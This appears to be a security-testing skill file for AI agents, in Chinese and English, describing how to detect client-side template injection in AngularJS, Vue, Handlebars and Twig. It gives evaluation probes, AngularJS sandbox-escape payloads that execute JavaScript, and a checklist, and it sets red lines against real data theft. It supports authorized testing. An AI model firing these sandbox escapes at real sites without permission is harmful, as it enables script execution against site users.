---
name: client-side-template-injection
description: >-
  Client-side template injection (CSTI) testing. Use when user input is
  rendered through a client-side template engine (AngularJS, Vue, Handlebars,
  Mustache, Twig in SSR) such that the expression is evaluated, not just
  displayed. Distinct from SSTI (server-side) — payload executes in the
  browser/JS context.
---

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。

> **本类 secbrowser 验证思路**：CSTI =「用户输入被前端模板引擎当表达式求值」。① 先确认模板语境：Angular（`{{ }}`）、Vue/Handlebars/Mustache（`{{ }}`/`{{{ }}}`）、Twig（`{{ }}`）。② 测：`{{7*7}}` 是否回显 `49`（求值信号）→ Angular sandbox escape `{{constructor.constructor('alert(1)')()}}`/`{{_ 'self'}}` → 其它引擎 `{{#if}}`/`a{{b}}c` 语法探测。③ 判定：响应/前端执行出现**求值结果**（49 / JS 执行）而非原样字符串——这是唯一硬信号。④ 红线：只测表达式求值**不实际外泄数据、不挂持久 XSS 链打管理员**；Angular sandbox escape 确认可达即止。

**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查
- 触发关键词：前端模板引擎回显、Angular/Vue/Handlebars/Mustache/Twig、输入在 `{{ }}` 上下文
- 核心检测：
```text
{{7*7}}                                  # 回显 49 = 求值
{{constructor.constructor('alert(1)')()}} # Angular sandbox escape
a{{b}}c                                  # 模板语法探测
```
- 验证要点：
  - `{{7*7}}` 是否变成 `49`（不是原样 `{{7*7}}`）
  - Angular：`{{x = {'y':''}.constructor.constructor}}` sandbox 逃逸链
  - Handlebars/Mustache：`{{#if}}`/`{{{ }}}` 三花括号 HTML 上下文
  - 与 SSTI 区分：CSTI 在浏览器/JS 上下文执行，SSTI 在服务器模板执行

# SKILL: Client-Side Template Injection (CSTI) — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: CSTI = user input evaluated by a client-side template engine (AngularJS, Vue, Handlebars, Mustache, Twig-in-SSR). Payload executes in the browser/JS context, not the server. Confirm with `{{7*7}}`→`49`. Distinct from SSTI.

## 1. CORE CONCEPT

```
输入被放进模板上下文：<div>{{userInput}}</div>
若框架把 userInput 当表达式求值：
  输入 {{7*7}}  -> 渲染出 49   (求值，非原样显示)
  进一步 -> sandbox escape -> 任意 JS 执行
```

## 2. DETECTION & PAYLOADS

### Evaluation probe
```text
{{7*7}}                 # -> 49 means expression evaluated
{{7*'7'}}               # -> 777 (string repeat) alt signal
```

### AngularJS sandbox escape (classic)
```text
{{constructor.constructor('alert(1)')()}}
{{x = {'y':''}.constructor.constructor; x('alert(1)')()}}
{{_ 'self'}}            # older angular
```

### Other engines
```text
Handlebars/Mustache:  {{{userInput}}}  (triple = HTML context)
Twig (SSR client):    {{ _self.templateName }}
a{{b}}c                # syntax probe for template grammar
```

## 3. TESTING CHECKLIST
```
□ 确认前端模板引擎语境（Angular/Vue/Handlebars/Twig）
□ {{7*7}} 是否回显 49（求值信号）
□ Angular sandbox escape 链可达性
□ Handlebars 三花括号 HTML 上下文
□ 与 SSTI 区分（执行上下文：浏览器 vs 服务器）
```

> 判定硬门槛：响应/前端出现**求值结果**（49 / JS 执行）而非原样字符串才构成发现；仅"输入被回显"不构成。红线：只测求值**不实际外泄数据、不挂持久 XSS 链打管理员**；sandbox escape 确认可达即止。
